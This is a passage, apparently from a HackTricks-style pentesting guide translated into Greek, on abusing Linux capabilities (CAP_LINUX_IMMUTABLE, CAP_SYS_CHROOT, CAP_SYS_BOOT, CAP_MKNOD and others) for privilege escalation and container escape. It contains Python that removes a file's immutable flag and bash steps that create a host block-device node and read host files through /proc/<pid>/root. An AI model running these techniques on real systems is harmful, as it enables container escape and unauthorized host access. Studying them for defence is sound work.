**Αυτή η δυνατότητα επιτρέπει την τροποποίηση σημαιών inode, όπως οι σημαίες immutable και append-only.** Δεν παρέχει άμεσα ευρύτερη κλιμάκωση προνομίων.<sup>[[14]](#references)</sup>

**Παράδειγμα με δυαδικό αρχείο**

Αν διαπιστώσετε ότι ένα αρχείο είναι immutable και η python έχει αυτήν τη δυνατότητα, μπορείτε να **αφαιρέσετε το χαρακτηριστικό immutable και να κάνετε το αρχείο τροποποιήσιμο:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Οι λειτουργίες `FS_IOC_GETFLAGS` και `FS_IOC_SETFLAGS` διαβάζουν και ενημερώνουν τις σημαίες inode· το `FS_IMMUTABLE_FL` είναι η σημαία immutable που καταργείται σε αυτό το παράδειγμα.<sup>[[27]](#references)</sup>

> [!TIP]
> Σημειώστε ότι συνήθως αυτό το χαρακτηριστικό immutable ορίζεται και καταργείται με:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

Το [**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) επιτρέπει την εκτέλεση της κλήσης συστήματος `chroot(2)`, η οποία μπορεί να επιτρέψει τη διαφυγή από ένα ανεπαρκώς διαμορφωμένο `chroot(2)` jail μέσω γνωστών τεχνικών.<sup>[[11]](#references)[[14]](#references)</sup>

Πρόκειται για **δυνατότητα διαφυγής από chroot jail, όχι για αυτόνομη διαφυγή από κοντέινερ στον κεντρικό υπολογιστή**. Δεν εκθέτει το σύστημα αρχείων του κεντρικού υπολογιστή ούτε παρακάμπτει τα δικαιώματά του. Αν η ρίζα του συστήματος αρχείων του κεντρικού υπολογιστή είναι ήδη προσαρτημένη ή προσβάσιμη μέσω του `/proc/<pid>/root`, η `chroot()` απλώς ορίζει αυτό το υπάρχον δέντρο ως ρίζα διαδρομών της διεργασίας. Ξεχωριστά, η αλλαγή των χώρων ονομάτων προσάρτησης με `setns(2)` απαιτεί τόσο `CAP_SYS_CHROOT` όσο και `CAP_SYS_ADMIN` στον χώρο ονομάτων χρήστη της διεργασίας που την καλεί, καθώς και `CAP_SYS_ADMIN` στον χώρο ονομάτων χρήστη στον οποίο ανήκει ο χώρος ονομάτων προσάρτησης προορισμού.<sup>[[14]](#references)</sup>

- [Πώς να ξεφύγετε από διάφορες λύσεις chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: εργαλείο διαφυγής από chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

Το [**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) επιτρέπει την εκτέλεση της κλήσης συστήματος `reboot(2)` για επανεκκίνηση του συστήματος, συμπεριλαμβανομένων εντολών όπως η `LINUX_REBOOT_CMD_RESTART2`· επιτρέπει επίσης τα `kexec_load(2)` και, από το Linux 3.17 και έπειτα, το `kexec_file_load(2)` για τη φόρτωση νέων πυρήνων ή υπογεγραμμένων πυρήνων για κατάρρευση, αντίστοιχα.<sup>[[14]](#references)</sup>

Μέσα σε ιδιωτικό χώρο ονομάτων PID, ένα υποστηριζόμενο αίτημα `reboot()` τερματίζει τη διεργασία init αυτού του χώρου ονομάτων αντί να επανεκκινήσει τον κεντρικό υπολογιστή. Επομένως, για να επηρεαστεί η επανεκκίνηση του κεντρικού υπολογιστή απαιτείται ο αρχικός χώρος ονομάτων PID, συνήθως μέσω κοινής χρήσης των PID του κεντρικού υπολογιστή. Η ανάληψη ελέγχου μέσω kexec απαιτεί επιπλέον συμβατή εικόνα, διαθέσιμη κλήση συστήματος και πολιτική κλειδώματος και υπογραφών που να το επιτρέπει. Μην ενεργοποιείτε καμία από τις δύο λειτουργίες σε κοινόχρηστο κεντρικό υπολογιστή απλώς για να επαληθεύσετε τη δυνατότητα:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

Το [**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) διαχωρίστηκε από το ευρύτερο **CAP_SYS_ADMIN** στο Linux 2.6.37, παρέχοντας συγκεκριμένα τη δυνατότητα χρήσης της κλήσης `syslog(2)`. Αυτή η δυνατότητα επιτρέπει την προβολή διευθύνσεων του πυρήνα μέσω του `/proc` και παρόμοιων διεπαφών όταν η ρύθμιση `kptr_restrict` είναι 1· η ρύθμιση αυτή ελέγχει την έκθεση των διευθύνσεων του πυρήνα. Από το Linux 2.6.39, η προεπιλεγμένη τιμή του `kptr_restrict` είναι 0, πράγμα που σημαίνει ότι οι διευθύνσεις του πυρήνα εκτίθενται, αν και πολλές διανομές την ορίζουν σε 1 (απόκρυψη διευθύνσεων από όλους εκτός από το uid 0) ή σε 2 (πάντα απόκρυψη διευθύνσεων) για λόγους ασφαλείας.<sup>[[14]](#references)</sup>

Επιπλέον, το **CAP_SYSLOG** επιτρέπει την πρόσβαση στην έξοδο του `dmesg` όταν η ρύθμιση `dmesg_restrict` έχει τιμή 1. Παρά αυτές τις αλλαγές, το **CAP_SYS_ADMIN** διατηρεί τη δυνατότητα εκτέλεσης λειτουργιών `syslog` λόγω ιστορικών προηγούμενων.<sup>[[14]](#references)</sup>

## CAP_MKNOD

Το [**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) επεκτείνει τη λειτουργικότητα της κλήσης συστήματος `mknod` πέρα από τη δημιουργία κανονικών αρχείων, FIFO (επώνυμων σωλήνων) ή υποδοχών τομέα UNIX. Επιτρέπει συγκεκριμένα τη δημιουργία ειδικών αρχείων, στα οποία περιλαμβάνονται:<sup>[[14]](#references)</sup>

- **S_IFCHR**: Ειδικά αρχεία χαρακτήρων, δηλαδή συσκευές όπως τα τερματικά.
- **S_IFBLK**: Ειδικά αρχεία μπλοκ, δηλαδή συσκευές όπως οι δίσκοι.

Αυτή η δυνατότητα είναι χρήσιμη για διεργασίες που χρειάζεται να δημιουργούν αρχεία συσκευών, όπως συσκευές χαρακτήρων ή μπλοκ.<sup>[[14]](#references)</sup>

Περιλαμβάνεται στο τεκμηριωμένο προεπιλεγμένο σύνολο δυνατοτήτων του Docker· επαληθεύστε την πραγματική διαμόρφωση χρόνου εκτέλεσης αντί να θεωρείτε δεδομένο ότι κάθε εγκατάσταση χρησιμοποιεί τις ίδιες προεπιλογές ([προεπιλεγμένη λίστα δυνατοτήτων του Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Για διαφυγή από κοντέινερ, το `CAP_MKNOD` μπορεί να δημιουργήσει έναν ελλείποντα χειριστή για μια πραγματική συσκευή του κεντρικού υπολογιστή, αλλά **δεν** δημιουργεί την υποκείμενη συσκευή και **δεν** παρακάμπτει το cgroup συσκευών. Η πλήρης αλυσίδα απαιτεί:

1. Ενεργό `CAP_MKNOD` στον αρχικό χώρο ονομάτων χρήστη, επειδή η δημιουργία συσκευών δεν περιορίζεται από χώρους ονομάτων.
2. Ο σωστός τύπος συσκευής block ή χαρακτήρων και οι κύριοι/δευτερεύοντες αριθμοί μιας πραγματικής συσκευής του κεντρικού συστήματος.
3. Άδεια του device-cgroup για το άνοιγμα αυτής της συσκευής.
4. Συμβατό πρόγραμμα ανάγνωσης που γνωρίζει το σύστημα αρχείων ή `CAP_SYS_ADMIN` για την προσάρτηση ενός συστήματος αρχείων block.
5. Δικαιώματα συστήματος αρχείων και LSM για τη δημιουργία και τη χρήση του κόμβου.

Για μια συσκευή block εργαστηρίου ext-family, της οποίας οι πραγματικοί κύριοι/δευτερεύοντες αριθμοί είναι `252:1`, η επικύρωση μόνο για ανάγνωση είναι:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Αντικαταστήστε τους αριθμούς με αυτούς που αναφέρει το `/sys/class/block/<device>/dev`. Αν η δημιουργία του κόμβου πετύχει, αλλά το άνοιγμά του επιστρέψει `Operation not permitted`, το device cgroup εξακολουθεί να αποκλείει την πρόσβαση. Αυτό είναι το συνήθες αποτέλεσμα σε ένα κοντέινερ που διαθέτει μόνο το προεπιλεγμένο `CAP_MKNOD` του Docker, χωρίς ρητή παραχώρηση πρόσβασης στη συσκευή.

Υπάρχει επίσης μια ξεχωριστή τεχνική **κλιμάκωσης τοπικών προνομίων με δύο σημεία πρόσβασης** , η οποία δεν πρέπει να συγχέεται με την άμεση πρόσβαση σε συσκευή του κοντέινερ. Μια διεργασία root σε κοντέινερ που μοιράζεται τον αρχικό χώρο ονομάτων χρηστών μπορεί να δημιουργήσει έναν κόμβο συσκευής block, ενώ ένα μη προνομιούχο κέλυφος στο κεντρικό σύστημα με αντίστοιχο UID ανοίγει αυτόν τον κόμβο μέσω του `/proc/<container-pid>/root`. Το άνοιγμα αξιολογείται τότε στο cgroup του κελύφους του κεντρικού συστήματος, οπότε η άρνηση πρόσβασης από το device cgroup του κοντέινερ δεν προστατεύει πλέον τη συσκευή.<sup>[[7]](#references)</sup>

Μέσα στο κοντέινερ, δημιουργήστε τον κόμβο και αφήστε μια διεργασία να εκτελείται με το UID του υπάρχοντος σημείου πρόσβασης στο κεντρικό σύστημα:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Από το υπάρχον κέλυφος του κεντρικού συστήματος με αυτό το UID, εντοπίστε το PID της διεργασίας του κοντέινερ που βρίσκεται σε αναμονή και χρησιμοποιήστε τη ρίζα του procfs της ως διαδρομή προς τη συσκευή:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Αυτή η αλυσίδα απαιτεί και τα δύο σημεία πρόσβασης, χώρο ονομάτων χρηστών με αντιστοίχιση ταυτοτήτων ή κοινόχρηστο, δικαίωμα διάσχισης του στόχου `/proc/<pid>/root`, πραγματική συσκευή με σωστούς κύριους/δευτερεύοντες αριθμούς και εξωτερικό cgroup που επιτρέπει το άνοιγμα. Τα `hidepid`, οι κανόνες πρόσβασης ptrace, ένα LSM, η ασυμβατότητα συστήματος αρχείων ή η επαναχαρτογράφηση του χώρου ονομάτων χρηστών μπορούν να την ακυρώσουν. Η ιστορική τεχνική είναι πολύτιμη ακριβώς επειδή εξηγεί πώς το `/proc/<pid>/root` μπορεί να παρακάμψει τον περιορισμό του device cgroup του *κοντέινερ*· δεν ισχυρίζεται ότι το `CAP_MKNOD` από μόνο του διαφεύγει από ένα κανονικά απομονωμένο κοντέινερ.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

Σε σύγχρονους πυρήνες Linux με δυνατότητες αρχείων, το **`CAP_SETPCAP`** επιτρέπει σε ένα νήμα να προσθέτει δυνατότητες από το σύνολο ορίων του στο κληρονομήσιμο σύνολό του, να αφαιρεί δυνατότητες από το σύνολο ορίων του και να αλλάζει τα securebits του. Δεν επιτρέπει σε μια διεργασία να παραχωρεί αυθαίρετα δυνατότητες σε άλλη διεργασία· αυτή η συμπεριφορά ισχύει μόνο σε πυρήνες πριν από την έκδοση 2.6.25, χωρίς υποστήριξη δυνατοτήτων αρχείων.<sup>[[14]](#references)</sup>

Η κλήση συστήματος `capset()` μπορεί να προσαρμόσει τα ίδια τα σύνολα effective, permitted και inheritable ενός νήματος, αλλά το νέο σύνολο permitted δεν μπορεί να περιέχει δυνατότητες έξω από το υπάρχον σύνολο permitted, ενώ οι ενημερώσεις του inheritable εξακολουθούν να υπόκεινται στους περιορισμούς του πυρήνα.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [AttackDefense (Pentester Academy) - Εργαστήρια κλιμάκωσης προνομίων με δυνατότητες Linux](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Κλιμάκωση προνομίων στο Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Βασικά στοιχεία κοντέινερ Linux: Δυνατότητες](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Δυνατότητες Linux 101](https://linux-audit.com/linux-capabilities-101/)
- [5] [Αξιοποίηση των δυνατοτήτων του Linux](https://www.linuxjournal.com/article/5737)
- [6] [Υπερβολικές δυνατότητες](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Κατάχρηση πρόσβασης για προσάρτηση χώρων ονομάτων mount μέσω του /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Δυνατότητες Linux: γιατί υπάρχουν και πώς λειτουργούν](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Κατανόηση των δυνατοτήτων στο Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC για παράκαμψη του seccomp όταν επιτρέπεται το ptrace](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Πώς να ξεφύγετε από διάφορες λύσεις chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - το αρχικό exploit διαφυγής από το Docker με CAP_DAC_READ_SEARCH, του Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - σελίδα εγχειριδίου Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Εκτέλεση κοντέινερ - Τεκμηρίωση Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - σελίδα εγχειριδίου Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
